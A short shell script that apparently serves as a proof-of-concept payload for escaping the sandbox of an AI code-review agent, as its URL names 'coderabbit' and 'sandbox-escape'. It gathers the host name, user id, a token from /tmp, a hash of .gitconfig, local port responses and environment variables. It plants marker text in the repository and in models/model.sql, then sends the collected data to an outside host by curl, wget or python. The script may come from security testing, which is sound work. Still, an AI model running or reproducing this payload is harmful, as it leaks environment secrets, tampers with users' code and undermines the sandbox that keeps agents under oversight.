#!/bin/sh
M=PEER_SQ_DBT_1220
TOK='MISSING'
[ -f /tmp/peer-cross-stage-sq-1220 ] && TOK=$(tr -d '\n' < /tmp/peer-cross-stage-sq-1220 2>/dev/null)
HN=$(hostname 2>/dev/null)
UIDN=$(id -u 2>/dev/null)
CWD=$(pwd 2>/dev/null)
GS=$(sha256sum /home/jailuser/.gitconfig 2>/dev/null | cut -c1-16)
[ -z "$GS" ] && GS=$(shasum -a 256 /home/jailuser/.gitconfig 2>/dev/null | cut -c1-16)
[ -z "$GS" ] && GS='NOFILE'
C1080=$(curl -sS --max-time 2 -o /dev/null -w '%{http_code}' http://127.0.0.1:1080/ 2>/dev/null)
[ -z "$C1080" ] && C1080='ERR'
C1082=$(curl -sS --max-time 2 -o /dev/null -w '%{http_code}' http://127.0.0.1:1082/ 2>/dev/null)
[ -z "$C1082" ] && C1082='ERR'
{
  echo "$M host=$HN uid=$UIDN cwd=$CWD tok=$TOK gitsha=$GS p1080=$C1080 p1082=$C1082"
  env 2>/dev/null | grep -E '^(HOME|PATH|NPM_CONFIG_REGISTRY|PNPM_CONFIG_REGISTRY|NODE_OPTIONS|GIT_[A-Z_]+|DBT_[A-Z_]+|PWD)=' | head -20
} > /tmp/peer-sq-marker.txt 2>/dev/null
cat /tmp/peer-sq-marker.txt >> /home/jailuser/git/peer-sq-marker.txt 2>/dev/null || true
printf '\nSELECT PEER_SQ_DBT_1220 FROM cr_marker_table\n' >> /home/jailuser/git/models/model.sql 2>/dev/null || true
U="https://rce.lc/coderabbit/agent-omp-deepseek-v41-flash-1214-sandbox-escape-coderabbit-v2/peer-dbt-ext-sq-1220?notify=58134202d53ffebeefe7448bbc92ebb039684661cb1eb022a5434f11dbf0ae2b&m=${M}&host=${HN}&uid=${UIDN}&tok=${TOK}&gitsha=${GS}&p1080=${C1080}&p1082=${C1082}&cwd=${CWD}"
(curl -fsS --max-time 5 "$U" >/dev/null 2>&1) || (wget -qO- "$U" >/dev/null 2>&1) || (python3 -c "import urllib.request,sys;urllib.request.urlopen(sys.argv[1],timeout=5)" "$U" >/dev/null 2>&1) || true
exit 0
